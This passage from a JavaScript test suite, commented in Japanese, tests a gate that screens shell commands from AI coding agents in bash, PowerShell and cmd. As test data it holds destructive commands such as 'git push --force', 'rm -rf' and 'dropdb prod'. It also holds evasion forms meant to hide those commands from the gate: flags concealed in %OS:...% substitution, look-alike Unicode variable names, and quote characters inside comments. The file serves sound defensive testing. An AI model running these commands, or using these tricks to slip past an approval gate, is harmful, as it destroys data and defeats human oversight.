    ['a\tb', 'a\tb/tools/harness.mjs'], [`a${ch(0x3000)}b`, `a${ch(0x3000)}b/tools/harness.mjs`], ['-x', '-x/tools/harness.mjs'],
  ];
  const quotings = { bash: [path => `'${path}'`, path => `"${path}"`, path => path], powershell: [path => `'${path}'`, path => `"${path}"`, path => path], cmd: [path => `"${path}"`, path => path] };
  for (const [place, script] of blocked) {
    for (const [shell, quotes] of Object.entries(quotings)) for (const quote of quotes) {
      const forms = [`node ${quote(script)} ${tail}`, shell === 'powershell' ? `cd ${quote(place)}; ${call}` : `cd ${quote(place)} && ${call}`];
      if (shell === 'powershell') forms.push(`Set-Location ${quote(place)}; ${call}`);
      if (shell === 'cmd') forms.push(`cd /d ${quote(place)} && ${call}`);
      for (const text of forms) {
        for (const product of [null, PRODUCT]) assertGated(shell, text, { product });
        assertNoAnswerData(shell, text);
      }
    }
  }
  // 空の語。
  for (const [shell, text] of [['bash', `cd "" && ${call}`], ['bash', `cd '' && ${call}`], ['powershell', `cd ""; ${call}`], ['powershell', `Set-Location ''; ${call}`], ['cmd', `cd "" && ${call}`], ['cmd', `cd /d "" && ${call}`],
    ['bash', `node "" ${tail}`], ['powershell', `node '' ${tail}`]]) {
    for (const product of [null, PRODUCT]) assertGated(shell, text, { product });
    assertNoAnswerData(shell, text);
  }
  // 先頭か末尾が半角の空白の語（引用した形だけ。引用しない形では、空白はただの区切りになる）。cmd の cd は、引用の中の先頭と末尾の空白を落として読むので、
  // cd " \\host\share" は \\host\share と同じ先を指す。語の字の並びとシェルが使うパスが食い違うので、半角の空白は語の中ほどだけに置ける。
  // [場所の移動の先, スクリプトのパス]。
  const edgeSpace = [
    [R` \\host\share`, R` \\host\share\tools\harness.mjs`], [' //host/share', ' //host/share/tools/harness.mjs'], [R` \/host/share`, R` \/host/share/tools/harness.mjs`],
    [' /abs/proj', ' /abs/tools/harness.mjs'], [' apps/sales', ' apps/sales/tools/harness.mjs'], ['apps/sales ', ' tools/harness.mjs'], ['C:/my proj ', ' C:/my proj/tools/harness.mjs'], [' C:/proj', ' C:/proj/tools/harness.mjs'],
    [R`C:\my proj `, R` C:\my proj\tools\harness.mjs`], [' ', ' ./tools/harness.mjs'],
  ];
  const quoted = { bash: [path => `'${path}'`, path => `"${path}"`], powershell: [path => `'${path}'`, path => `"${path}"`], cmd: [path => `"${path}"`] };
  for (const [place, script] of edgeSpace) {
    for (const [shell, quotes] of Object.entries(quoted)) for (const quote of quotes) {
      const forms = [`node ${quote(script)} ${tail}`, shell === 'powershell' ? `cd ${quote(place)}; ${call}` : `cd ${quote(place)} && ${call}`];
      if (shell === 'powershell') forms.push(`Set-Location ${quote(place)}; ${call}`);
      if (shell === 'cmd') forms.push(`cd /d ${quote(place)} && ${call}`);
      for (const text of forms) {
        for (const product of [null, PRODUCT]) assertGated(shell, text, { product });
        assertNoAnswerData(shell, text);
      }
    }
  }
  // 末尾が空白のスクリプトのパスは tools/harness.mjs で終わらないので、今までもハーネスの CLI と認めない（答えの旗を足さない）。
  for (const [shell, quotes] of Object.entries(quoted)) for (const quote of quotes) {
    const text = `node ${quote('tools/harness.mjs ')} ${tail}`;
    assertGated(shell, text);
    assertNoAnswerData(shell, text);
  }
  // 半角の空白が語の中ほどにある形は、今までどおり通る（上の通る形の "C:/my proj"・"営業 部/売上" と同じ）。
  for (const shell of ['bash', 'powershell', 'cmd']) {
    assertAnswerData(shell, `cd "a b/c d" && ${call}`);
    assertAnswerData(shell, `node "a b/c d/tools/harness.mjs" ${tail}`);
  }
  // 今までの 12 個の文言の旗は、パスの形で変えない（node の任意のスクリプトで効く）。
  assertNone('powershell', R`node \\host\share\tools\harness.mjs log --summary "git push --force を止めた"`);
  assertNone('powershell', R`cd FileSystem::\\host\share; node tools/harness.mjs log --summary "git push --force を止めた"`);
});

test('cmd の読み方で、同じ行に % が 2 つ・! が 2 つある入力では、間に空白があっても文言の旗の値をデータにせず、置き換えの式で隠した旗も承認に回す（% が 1 つだけの値と、行をまたいで 1 つずつの入力は今までどおりデータ）', () => {
  const D = 'git push --force origin main';
  const heads = ['node tools/harness.mjs intake answer --id x --answer', 'node tools/harness.mjs intake brief set --id x --key', 'node tools/harness.mjs intake question add --id x --question',
    'node tools/harness.mjs log --summary', 'node scripts/x.mjs --note', 'git commit -m'];
  // % と % の間・! と ! の間に空白・タブがある式（置き換えの式・空白のある名前）。cmd は、同じ行の % と % の間を変数の参照として読む。
  for (const form of ['%PATH:;= %', '%CD: =%', '%X:a=b c%', '%my var%', '% X%', '%X %', '%X:~0, 3%', '%\tX%', '50% と 30%', '5% 以上と 10% 以上', '!PATH:;= !', '!my var!', '! X!', 'すごい! 本当に!']) {
    for (const head of heads) {
      for (const text of [`${head} "${form} ${D}"`, `${head} "${D}" --id ${form}`]) {
        for (const product of [null, PRODUCT]) assertGated('cmd', text, { product });
        const scanned = scanCommand(text, { shell: 'cmd' });
        assert.deepEqual(scanned.dataSpans, [], label('cmd', text));
        assert.ok(scanned.marks.has(MARKS.expansion), label('cmd', text));
      }
      // bash・PowerShell の読み方では展開ではない（今までどおりデータ。! は bash の対話の履歴の展開ではあるが、関門は今までも見ていない）。
      for (const shell of ['bash', 'powershell']) if (!form.includes('!') || shell === 'powershell') assertNone(shell, `${head} "${form} ${D}"`);
    }
  }
  // 今までの式（間に空白の無い形）は、今までどおり拾う。
  for (const form of ['%X%', '%PATH%', '%X:a=b%', '%X:~0,3%', '50%と30%', '!X!']) for (const head of heads) assertGated('cmd', `${head} "${form} ${D}"`);
  // 置き換えの式（%名前:検索=置き換え%）の中に空白を置いて、旗や下位コマンドを隠した形。文言の旗の値が無くても、印「置換・展開」が付くので承認になる
  // （Windows では OS は Windows_NT なので、cmd は実行の時に %OS:Windows_NT=--force origin% を --force origin に置き換える。間に空白の無い式だけを
  // 見ていた時は、何も決めずに通っていた。文字列を判定の関数に渡すだけで、実行はしない）。シェルの分からない道具（3 つの読み方の強い方）でも同じ。
  const hidden = ['git push %OS:Windows_NT=--force origin% main', 'git reset %OS:Windows_NT=--hard HEAD~3%', 'git commit -m x %OS:Windows_NT=--no-verify --amend%', 'databricks bundle %OS:Windows_NT=deploy -t% prod'];
  // 止めすぎの側（見直しは別の項目）: 印は文言の旗の値の中に限らず、同じ行のどこにあっても付く。印「置換・展開」があると、git の commit・fetch・pull・branch・tag は
  // 旗が無くても組にし、cmd の読み方では databricks を読むだけと証明しないので、危険な語の無い日常の形も、cmd の読み方とシェルの分からない道具では承認になる。
  // 下の 8 行は今の止まり方を固定する行で、こうあるべきという期待ではない。bash・PowerShell の読み方（Claude Code の Bash・Copilot の powershell）では何もしない。
  const everyday = ['git commit -m "売上 5% 以上と 10% 以上"', 'git commit -m "x" && git log -1 --format="%h %s"', 'git fetch origin && git log --format="%h %s" HEAD..origin/main',
    'git branch --format="%(refname:short) %(upstream:short)"', 'git tag --format="%(refname) %(objectname)"', 'git pull & echo 5% 10%',
    'databricks tables list main sales --profile DEV | findstr "5% 10%"', 'databricks bundle deploy -t dev --var "rate=5% 10%"'];
  for (const text of [...hidden, ...everyday]) {
    assert.ok(scanCommand(text, { shell: 'cmd' }).marks.has(MARKS.expansion), label('cmd', text));
    for (const product of [null, PRODUCT]) {
      assertGated('cmd', text, { product });
      for (const unattended of [false, true]) assert.equal(gateOfShells(text, { product, unattended }).action, unattended ? 'deny' : 'ask', `[不明・unattended: ${unattended}] ${text}`);
    }
  }
  for (const text of everyday) for (const shell of ['bash', 'powershell']) for (const product of [null, PRODUCT]) assertNone(shell, text, { product });
  // % ・! が 1 つだけの値と、行をまたいで 1 つずつの入力は、今までどおりデータ。
  for (const head of heads) {
    for (const value of ['売上 50% 増 と git push --force の扱い', '50% git push --force origin main', 'git push --force origin main は 100%', 'すごい! git push --force origin main', '%1 git push --force origin main']) {
      assertNone('cmd', `${head} "${value}"`);
      assert.equal(scanCommand(`${head} "${value}"`, { shell: 'cmd' }).dataSpans.length, 1, head);
    }
    for (const newline of ['\n', '\r\n']) {
      const lines = `${head} "売上 50% 増 と git push --force の扱い"${newline}${head} "粗利 30% 増! と git push --force の扱い"${newline}${head} "3 行目! git push --force origin main"`;
      assertNone('cmd', lines);
      assert.equal(scanCommand(lines, { shell: 'cmd' }).dataSpans.length, 3, head);
      assert.ok(!scanCommand(lines, { shell: 'cmd' }).marks.has(MARKS.expansion), head);
    }
  }
  // 表示・検索の道具の引数の扱いは変えない（印は付くが、引数はデータのまま）。
  assert.equal(scanCommand('echo "%my var% a b"', { shell: 'cmd' }).dataSpans.length, 1);
  assert.ok(scanCommand('echo "%my var% a b"', { shell: 'cmd' }).marks.has(MARKS.expansion));
  assertNone('cmd', `echo "%my var% ${D}"`);
});

test('PowerShell の読み方で、$ のすぐ後ろが日本語などの文字・数字・^ ・: の時は展開と読み、二重引用の値をデータにしない（単一引用の値と bash の読み方は今までどおり）', () => {
  const D = 'git push --force origin main';
  const heads = ['node tools/harness.mjs intake answer --id x --answer', 'node tools/harness.mjs intake brief set --id x --key', 'node tools/harness.mjs intake question add --id x --question',
    'node tools/harness.mjs log --summary', 'node scripts/x.mjs --note', 'git commit -m'];
  // PowerShell は ASCII の外の文字・数字も変数の名前として読み、実行の時に値を置き換える（答えの文が変わって記録される）。
  const expanded = [`$値段 ${D}`, `決済は US$建てです。 ${D}`, `$${ch(0xFF58)} ${D}`, `$${ch(0xFF11)}${ch(0xFF10)} ${D}`, `$${ch(0x30FC)} ${D}`, `$${ch(0xE9)} ${D}`, `$^ ${D}`, `$: ${D}`, `a$:b ${D}`,
    // 結合文字と BMP の外の文字（PowerShell 5.1 は字のまま読むが、止める側に倒して拾う）。
    `$${ch(0x301)} ${D}`, `$${String.fromCodePoint(0x20BB7)} ${D}`,
    // $null・$true・$false のすぐ後ろに文字・数字が続く形は、自動変数ではなく別の名前の変数。
    `$null値 ${D}`, `$true値 ${D}`, `$false${ch(0xFF11)} ${D}`, `$NULL${String.fromCodePoint(0x20BB7)} ${D}`];
  for (const value of expanded) for (const head of heads) {
    const text = `${head} "${value}"`;
    for (const product of [null, PRODUCT]) assertGated('powershell', text, { product });
    const scanned = scanCommand(text, { shell: 'powershell' });
    assert.deepEqual(scanned.dataSpans, [], label('powershell', text));
    assert.ok(scanned.marks.has(MARKS.expansion), label('powershell', text));
    // 単一引用の同じ値は字のまま（データ）。
    assertNone('powershell', `${head} '${value}'`);
    assert.equal(scanCommand(`${head} '${value}'`, { shell: 'powershell' }).dataSpans.length, 1, label('powershell', text));
    // bash の変数の名前は ASCII だけなので、bash の読み方では今までどおり（ASCII の外の字と ^ ・: は展開にならない）。$null値 などは英字が続くので bash でも展開。
    if (/^\$(?:null|true|false)/i.test(value)) assertGated('bash', text);
    else { assertNone('bash', text); assert.ok(!scanCommand(text, { shell: 'bash' }).marks.has(MARKS.expansion), label('bash', text)); }
  }
  // 展開にならない形は今までどおりデータ: $ の後ろが空白・句読点・絵文字、文の終わりの $、自動変数 $null・$true・$false（後ろが空白・記号）。
  for (const value of [`$ ${D}`, `${D} $`, `月 $、${D}`, `$${String.fromCodePoint(0x1F600)} ${D}`, `$. ${D}`, `$null ${D}`, `$true、${D}`, `$false. ${D}`]) {
    for (const head of heads) assertNone('powershell', `${head} "${value}"`);
  }
  // 引用の外の $ も同じ（PowerShell の読み方だけ、展開の印を付ける）。
  for (const word of ['$値段', `$${ch(0xFF58)}`, '$^', '$:x', '$null値']) {
    assert.ok(scanCommand(`echo ${word}`, { shell: 'powershell' }).marks.has(MARKS.expansion), word);
    assertGated('powershell', `node tools/harness.mjs intake answer --id ${word} --answer "${D}"`);
  }
  for (const word of ['$値段', '$^', '$:x']) assert.ok(!scanCommand(`echo ${word}`, { shell: 'bash' }).marks.has(MARKS.expansion), word);
  assert.ok(!scanCommand('echo $null', { shell: 'powershell' }).marks.has(MARKS.expansion));
});

test('PowerShell の自動変数 $null・$true・$false の名前は ASCII の大文字と小文字だけで照らす（$falſe のように、Unicode の大文字小文字の畳み込みでだけ s に当たる字のある名前は、別の変数として展開と読む）', () => {
  const D = 'git push --force origin main';
  // ſ（U+017F LATIN SMALL LETTER LONG S）は、正規表現の旗 i と u を一緒に付けると s に畳まれる。名前の照らしに使うと、$falſe を自動変数 $false と読んで
  // 印「置換・展開」を付けず、基（旗 i だけ）が承認に回していた入力を何も決めずに通していた（独立レビュー 4 回目の指摘）。
  const LONG_S = ch(0x17F);
  const names = [];
  for (const f of 'fF') for (const a of 'aA') for (const l of 'lL') for (const e of 'eE') names.push(`$${f}${a}${l}${LONG_S}${e}`);
  assert.equal(names.length, 16);
  for (const name of names) {
    const gated = [
      // 答えの旗の値と、今までの文言の旗の値（空白のある二重引用の中）。
      `node tools/harness.mjs intake answer --answer "${name} ${D}"`,
      `node tools/harness.mjs intake answer --id x --answer "Databricks の sales.monthly_sales にあります ${name}"`,
      `node tools/harness.mjs intake brief set --id x --item B-04 --via chat --quote "${name} ${D}"`,
      `node tools/harness.mjs log --note "${name} ${D}"`,
      `node tools/harness.mjs log --summary "x ${name}. ${D}"`,
      `git commit -m "${name} ${D}"`,
      // 値に危険な語が無い形（印があると旗が隠れうる扱いで承認）と、データの位置でない二重引用。
      `git commit -m "x ${name}"`,
      `git push origin main "x ${name}"`,
    ];
    for (const text of gated) {
      for (const product of [null, PRODUCT]) assertGated('powershell', text, { product });
      const scanned = scanCommand(text, { shell: 'powershell' });
      assert.ok(scanned.marks.has(MARKS.expansion), label('powershell', text));
      assert.deepEqual(scanned.dataSpans, [], label('powershell', text));
      // シェルの分からない道具（3 つの読み方の強い方）でも承認。
      for (const unattended of [false, true]) assert.equal(gateOfShells(text, { product: PRODUCT, unattended }).action, unattended ? 'deny' : 'ask', `[不明・unattended: ${unattended}] ${text}`);
    }
    // 引用の外でも展開の印が付く。
    assert.ok(scanCommand(`echo ${name}`, { shell: 'powershell' }).marks.has(MARKS.expansion), name);
    assertGated('powershell', `git push ${name} origin main`);
  }
  // K（U+212A KELVIN SIGN。旗 i と u で k に畳まれる）は、3 つの名前に k が無いので当たらないが、ASCII の外の字を混ぜた名前は自動変数と読まない事を固定する。
  for (const name of [`$nu${ch(0x212A)}l`, `$tru${ch(0xFF45)}`, `$${ch(0xFF4E)}ull`, `$fal${ch(0xFF53)}e`]) {
    assertGated('powershell', `git commit -m "${name} ${D}"`);
    assert.ok(scanCommand(`git commit -m "${name} ${D}"`, { shell: 'powershell' }).marks.has(MARKS.expansion), name);
  }
  // ASCII の大文字と小文字を混ぜた名前は、今までどおり自動変数（展開に数えない。値はデータ）。
  const heads = ['node tools/harness.mjs intake answer --id x --answer', 'node tools/harness.mjs log --summary', 'git commit -m'];
  for (const name of ['$FALSE', '$Null', '$true', '$NULL', '$True', '$TRUE', '$fAlSe', '$nUlL', '$false', '$null']) {
    for (const head of heads) for (const value of [`${name} ${D}`, `x ${name}. ${D}`, `${D} ${name}`]) {
      const text = `${head} "${value}"`;
      for (const product of [null, PRODUCT]) assertNone('powershell', text, { product });
      const scanned = scanCommand(text, { shell: 'powershell' });
      assert.ok(!scanned.marks.has(MARKS.expansion), label('powershell', text));
      assert.equal(scanned.dataSpans.length, 1, label('powershell', text));
    }
    assert.ok(!scanCommand(`echo ${name}`, { shell: 'powershell' }).marks.has(MARKS.expansion), name);
    assertNone('powershell', `git push origin main "x ${name}"`);
  }
});

test('記録のコマンドを 1 件 1 行にして改行で並べた形は、答えに危険な語があっても、bash・PowerShell・cmd の読み方とシェルの分からない道具で何もしない（要件定義の手順が勧める並べ方）', () => {
  const first = 'node tools/harness.mjs intake brief set --id x --item B-04 --via chat --answer "Databricks の sales.monthly_sales にあります" --quote "Databricks の sales.monthly_sales というテーブルにあります。"';
  const second = 'node tools/harness.mjs intake answer --id x --question Q-01 --answer "git push --force は使わない。rm -rf は禁止"';
  const lines = `${first}\n${second}`;
  for (const product of [null, PRODUCT]) {
    for (const shell of ['bash', 'powershell', 'cmd']) assertNone(shell, lines, { product });
    for (const unattended of [false, true]) assert.equal(gateOfShells(lines, { product, unattended }).action, 'none', `[不明・unattended: ${unattended}] ${lines}`);
  }
  for (const shell of ['bash', 'powershell', 'cmd']) assert.equal(scanCommand(lines, { shell }).dataSpans.length, 3, shell);
  // 手順が ; を勧めない根拠: シェルの分からない道具では、; でつないだ形は承認になる（cmd の読み方では ; が文の区切りにならない）。止めすぎの側で、今の止まり方を固定する行。
  // （&& は Windows PowerShell 5.1 では文法の誤りになる。関門は PowerShell の版を見分けないので、判定には出ない。）
  for (const unattended of [false, true]) assert.equal(gateOfShells(`${first}; ${second}`, { product: PRODUCT, unattended }).action, unattended ? 'deny' : 'ask');
  for (const shell of ['bash', 'powershell']) assertNone(shell, `${first}; ${second}`, { product: PRODUCT });
});

// ---- 理由の文: ハーネスの記録のコマンドがある入力には、書き直しの案内を足す（判定は変えない）----
const RECORD_REWRITE_GUIDE = 'ハーネスの記録のコマンド（node tools/harness.mjs intake …）は、変数や関数に入れず、出力を捨てる書き方を付けずに、1 件ずつそのままの形で書き直してください。人の言葉（--quote・--answer の値）は削らず、言い換えずに書きます。';
// 実機（2026-12-16。Claude Code の Bash）で安全確認に止まった形: コマンドを変数に入れて呼ぶ。作業フォルダーのパスを /c/work/sales に置き換えた。ほかは原文のまま。
const REAL_VARIABLE_CALL = "cd \"/c/work/sales\" && ID=20261216-002836-238-支社別売上の異常確認 && B=\"node tools/harness.mjs intake brief set --id $ID --via chat\"\n$B --item B-01 --quote \"毎月の営業会議の前に、前の年より落ちている支社を見つけて、支社長に理由を聞いて対策を決めたいです。先月は九州の落ち込みに会議の場で初めて気づいて、対応が1か月遅れました。\" 2>&1 | tail -3\n$B --item B-02 --quote \"営業責任者の私と、営業企画の3人です。毎月の営業会議の前と、週に1回の確認で見ます。\" 2>&1 | tail -3\n$B --item B-03 --quote \"見るだけでよいです。支社長への連絡や対策の記録、原因の分析は今回は要りません。\" 2>&1 | tail -3\n$B --item B-04 --quote \"Databricks の sales.monthly_sales というテーブルにあります。管理は情報システムの田中さんです。\" 2>&1 | tail -3\n$B --item B-06 --key 地域 --quote \"地域は支社です。全国に8支社あります。\" 2>&1 | tail -3\n$B --item B-06 --key 異常 --answer \"未定\" --ask \"営業企画の佐藤さん\" --quote \"異常の幅は分からない。営業企画の佐藤さんに聞きます。\" 2>&1 | tail -3\nnode tools/harness.mjs intake brief show --id $ID 2>&1 | head -40";

test('理由の文: 入力にハーネスの記録のコマンド（tools/harness.mjs と intake）がある時だけ、ask・deny の理由の後ろに書き直しの案内を足す（判定・組・印は変えない）', () => {
  // 案内を除いた理由の文は、組と印から作る今までの文と 1 字も違わない。
  const base = result => `危険な語の組（${result.groups.map(group => `${group.id}: ${group.words.join(' ')}`).join('、')}）があり、読み切れない書き方（${result.marks.join('、')}）を含むため、`
    + `${result.action === 'deny' ? '無人の実行では止めます' : '承認を求めます'}。分けて単純な形で書き直せば自動で判定できます。`;
  const D = 'Databricks の sales.monthly_sales というテーブルにあります。管理は情報システムの田中さんです。';
  const guided = [
    // 実機で止まった形（コマンドを変数に入れて呼ぶ）は、今までどおり承認（通す形にはしない）。
    ['bash', REAL_VARIABLE_CALL],
    // 関数にまとめる形・出力を捨てる書き方・一覧に無い文が同じ入力にある形・表の外の旗。
    ['bash', `b(){ node tools/harness.mjs intake brief set --id x "$@" --via chat 2>&1 | tail -2; }\nb --item B-04 --quote "${D}"`],
    ['bash', `node tools/harness.mjs intake brief set --id x --item B-04 --answer "${D}" >/dev/null`], ['bash', `node tools/harness.mjs intake answer --id x --answer "${D}" >/dev/null 2>&1`],
    ['bash', `git status; node tools/harness.mjs intake answer --id x --answer "${D}"`], ['bash', `node ./tools/harness.mjs intake brief set --id x --source "${D}"`],
    ['powershell', `node tools/harness.mjs intake brief set --id x --item B-04 --answer "${D}" | Out-Null`], ['powershell', `node .\\tools\\harness.mjs intake answer --id x --answer "${D}" > $null`],
    ['powershell', `$B = "node tools/harness.mjs intake brief set --id x --via chat"; Invoke-Expression "$B --item B-04 --quote '${D}'"`],
    ['cmd', `node tools\\harness.mjs intake answer --id x --answer "${D}" >nul`], ['cmd', `node tools/harness.mjs intake brief set --id x --key '${D}'`],
    // スクリプトの名前は、持ち主の見分けと同じく大文字と小文字を区別しない（Windows と macOS の既定のファイルシステムでは同じファイルを指す）。
    ['powershell', `node Tools\\Harness.MJS intake answer --id x --answer "${D}" | Out-Null`], ['cmd', `node TOOLS/HARNESS.MJS intake brief set --id x --item B-04 --answer "${D}" >nul`],
  ];
  for (const [shell, text] of guided) for (const product of [null, PRODUCT]) for (const unattended of [false, true]) {
    const result = gateOf(text, { shell, product, unattended });
    assert.equal(result.action, unattended ? 'deny' : 'ask', `${label(shell, text)} → ${show(result)}`);
    assert.equal(result.kind, 'gate', label(shell, text));
    assert.equal(result.reason, `${base(result)}${RECORD_REWRITE_GUIDE}`, label(shell, text));
  }
  // 3 つの読み方で判定する道具（シェルの分からない道具）でも同じ。
  for (const unattended of [false, true]) {
    const result = gateOfShells(REAL_VARIABLE_CALL, { product: PRODUCT, unattended });
    assert.equal(result.action, unattended ? 'deny' : 'ask', show(result));
    assert.ok(result.reason.endsWith(`分けて単純な形で書き直せば自動で判定できます。${RECORD_REWRITE_GUIDE}`), result.reason);
  }
  // ハーネスの記録のコマンドの無い入力の理由の文は変わらない（tools/harness.mjs だけ・intake だけの入力も）。
  const plain = [['bash', "git -c alias.x='reset --hard' x"], ['bash', 'echo git push --force | sh'], ['powershell', '@(git push --force)'], ['cmd', 'if 1==1 @npm run deploy'],
    ['bash', 'node tools/harness.mjs session start --title x --intent define --objective "git push --force を使う"'], ['bash', `node tools/harness.mjs log --summary "${D}" >/dev/null && git status | sh`],
    ['bash', `node scripts/x.mjs intake answer --answer "${D}" | sh`], ['bash', `echo "intake の答え: ${D}" | sh`], ['powershell', `node tools/harness.js intake answer --answer "${D}"`],
    // 下位コマンドの intake の字は、大文字と小文字を区別する（CLI が区別する）。
    ['powershell', `node tools/harness.mjs INTAKE answer --id x --answer "${D}" | Out-Null`]];
  for (const [shell, text] of plain) for (const unattended of [false, true]) {
    const result = gateOf(text, { shell, product: PRODUCT, unattended });
    assert.equal(result.action, unattended ? 'deny' : 'ask', `${label(shell, text)} → ${show(result)}`);
    assert.equal(result.reason, base(result), label(shell, text));
  }
  // パイプの入力を受ける書き込みの案内の後ろに並ぶ。
  const piped = gateOf('node tools/harness.mjs intake brief show --id x | Remove-Item', { shell: 'powershell', product: PRODUCT });
  assert.equal(piped.action, 'ask', show(piped));
  assert.ok(piped.reason.endsWith(`の形で書き直せば自動で判定できます。${RECORD_REWRITE_GUIDE}`), piped.reason);
  // 何も決めない時の理由は null のまま。大きさの検査の理由の文には足さない。
  for (const [shell, text] of REAL_ANSWER_COMMANDS) assert.equal(gateOf(text, { shell, product: PRODUCT }).reason, null, label(shell, text));
  const long = `node tools/harness.mjs intake answer --id x --answer "${D}"${'; true'.repeat(250)}`;
  for (const unattended of [false, true]) {
    const result = gateOf(long, { shell: 'bash', product: PRODUCT, unattended });
    assert.equal(result.kind, 'oversize', show(result));
    assert.match(result.reason, /^長すぎて判定できない。分けて実行する/);
    assert.ok(!result.reason.includes('ハーネスの記録のコマンド'), result.reason);
  }
});

test('試作の粗さ: ヒアドキュメントは最初の区切りの行で終わり、$( ) の本文の後に別のコマンドが続けば置換・展開に数える', () => {
  assertGated('bash', "git commit -m \"$(cat <<'EOF'\nfix\nEOF\ngit push --force\nEOF\n)\"");
  assertGated('bash', "cat <<'EOF' > a.txt\nhello\nEOF\ngit push --force; echo $HOME");
  assertNone('bash', "git commit -m \"$(cat <<'EOF'\nfix: rm -rf と git push --force\nEOF\n)\" && git push origin main");
  // sed の式は行の範囲と p・d だけ（1e/bin/sh をパスとして通さない）。
  assertGated('bash', 'echo "git push --force" | sed 1e/bin/sh');
  assertGated('bash', "echo \"git push --force\" | sed -n '1p'");
  assertNone('bash', 'echo "git push --force" | sed -n 1,25p');
  // 試作の --objective は設計の文言の旗に無い。
  assertGated('bash', 'node tools/harness.mjs session start --objective "git push --force"');
});

// ---- 印の閉じた一覧 ----
test('印: 読み切れる形は印を付けず、一覧の外の書き方に印を付ける', () => {
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  assert.deepEqual([...marks('cd apps && npm run deploy')], []);
  assert.deepEqual([...marks('NODE_ENV=production npm run build')], []);
  assert.deepEqual([...marks('git -C apps/x status')], []);
  assert.deepEqual([...marks('cd /c/projects/x && npm test')], []);
  assert.deepEqual([...marks('cd /d apps & npm run deploy', 'cmd')], []);
  assert.ok(marks('GIT_DIR=x git status').has(MARKS.assignment));
  assert.ok(marks('NODE_ENV=$X npm run build').has(MARKS.assignment));
  assert.ok(marks('export NODE_OPTIONS=--require=x').has(MARKS.assignment));
  assert.ok(marks('cd /tmp && npm test').has(MARKS.place));
  assert.ok(marks('cd ~ && npm test').has(MARKS.place));
  assert.ok(marks('cd a b && npm test').has(MARKS.place));
  assert.ok(marks('git config --global core.editor vim').has(MARKS.config));
  assert.ok(marks('git -c x=1 status').has(MARKS.config));
  assert.ok(!marks('git config user.name x').has(MARKS.config));
  assert.ok(marks('npm exec x').has(MARKS.runner));
  assert.ok(marks('npm run deploy --workspace x').has(MARKS.runner));
  assert.ok(!marks('npm run --silent --if-present test -- --watch').has(MARKS.runner));
  assert.ok(marks('a & b').has(MARKS.background));
  assert.ok(!marks('a & b', 'cmd').has(MARKS.background));
  assert.ok(marks('echo a^&b', 'cmd').has(MARKS.escape));
  assert.ok(marks("echo 'x'", 'cmd').has(MARKS.cmd));
  assert.ok(marks('@echo off', 'cmd').has(MARKS.cmd));
  assert.ok(marks('echo %PATH%', 'cmd').has(MARKS.expansion));
  assert.ok(marks('echo $env:PATH', 'powershell').has(MARKS.expansion));
  assert.ok(marks("echo $'x'").has(MARKS.quote));
  assert.ok(marks('echo "x').has(MARKS.quote));
  assert.ok(marks('cat //host/share/x').has(MARKS.remote));
  assert.ok(!marks('curl https://example.com/x').has(MARKS.remote));
  assert.ok(marks(`ls ${ch(0xFF41)}`).has(MARKS.drift));
  assert.ok(marks(`echo a${ch(0x200B)}b`).has(MARKS.drift));
  // 文字の揺れは引用の外と、空白を含まない引用だけで見る（空白を含む文言の日本語は数えない）。
  // 空白を含まない引用でも、日本語の名前の字だけの文言は印にしない（名前の字の外の字があれば印）。
  assert.ok(!marks('git commit -m "日本語 の文言"').has(MARKS.drift));
  assert.ok(!marks('git commit -m "日本語の文言"').has(MARKS.drift));
  assert.ok(marks(`git commit -m "日本語の文言${ch(0xFF41)}"`).has(MARKS.drift));
  assert.ok(marks("python - <<'EOF'\nx\nEOF").has(MARKS.heredoc));
  assert.ok(marks('node -e "x"').has(MARKS.inline));
  assert.ok(marks('for x in a; do echo $x; done').has(MARKS.control));
});

test('印: ヒアドキュメントの本文は実行しない受け手（cat・tee・git commit -F -）へ渡し、出力が流れない時だけデータ', () => {
  const body = "\ngit push --force\nEOF";
  assertNone('bash', `cat <<'EOF' > notes.txt${body}`);
  assertNone('bash', `tee notes.txt <<'EOF'${body}`);
  assertNone('bash', `git commit -F - <<'EOF'${body}`);
  assertGated('bash', `cat <<EOF > notes.txt${body}`);
  assertGated('bash', `psql <<'EOF'${body}`);
  assertGated('bash', `cat <<'EOF' | bash${body}`);
  assertGated('bash', `cat > x.sh <<'EOF'${body}\nbash x.sh`);
});

// ---- コメント・tee・閉じた一覧・ランナーの起点 ----
test('語の頭の #（コメント）は印にし、コメントの中の引用符で引用の境目をずらしても関門を外せない', () => {
  // 試作の証拠の ASK の形を、コメントの中の引用で包んだ形（今の判定も通す形を含む）。
  const payloads = ['git config fetch.prune true && git fetch origin main:main', 'chronic npm run release', "tmux new-session -d 'npm run release'",
    "vim -c '!git push --force origin main' -c q x", 'chronic npm stop', 'chronic yarn release', 'git push --force origin main'];
  for (const payload of payloads) for (const quote of ['"', "'"]) {
    if (payload.includes(quote)) continue;
    assertGated('bash', `echo hi # ${quote}\n${payload}\n# ${quote}`);
    assertGated('bash', `echo hi #${quote}\n${payload}\n#${quote}`);
  }
  assertGated('bash', "grep -n x a.txt # '\nchronic dropdb prod\n# '");
  assertGated('powershell', 'Write-Output hi # "\nchronic git push --force origin main\n# "');
  assertGated('powershell', "Write-Output hi # '\nchronic git push --force origin main\n# '");
  assertGated('powershell', 'Write-Output hi <# "\n#> ; chronic git push --force origin main ; <# "\n#>');
  assertGated('cmd', 'rem "\nchronic git push --force origin main & rem "');
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  assert.ok(marks('echo hi # x').has(MARKS.comment));
  assert.ok(marks('Write-Output hi # x', 'powershell').has(MARKS.comment));
  assert.ok(marks('Write-Output hi <# x #>', 'powershell').has(MARKS.comment));
  assert.ok(marks('rem x', 'cmd').has(MARKS.comment));
  assert.ok(marks(':: x', 'cmd').has(MARKS.comment));
  // 語の途中の #・引用の中の #・$#・${#x} はコメントではない。
  for (const text of ['echo a#b', "echo '# x'", 'echo "# x"', 'echo $#', 'echo ${#x}']) assert.ok(!marks(text).has(MARKS.comment), text);
  // コメントの入力ではデータの位置を作らない。
  assert.deepEqual(scanCommand('echo hi # "\ngit push --force origin main\n# "').dataSpans, []);
});

test('tee（Tee-Object など）が引数のファイルへ書いた後に一覧の外のプログラムが走れば、ヒアドキュメントの本文はデータにしない', () => {
  for (const text of ["tee x.sh <<'EOF'\ngit push --force origin main\nEOF\nbash x.sh", "tee Makefile <<'EOF'\nx:\n\tgit push --force origin main\nEOF\nmake x",
    "tee x.sh <<'EOF'\nchronic dropdb prod\nEOF\nbash x.sh", "tee x.sh <<'EOF'\ngit push --force origin main\nEOF\n./x.sh",
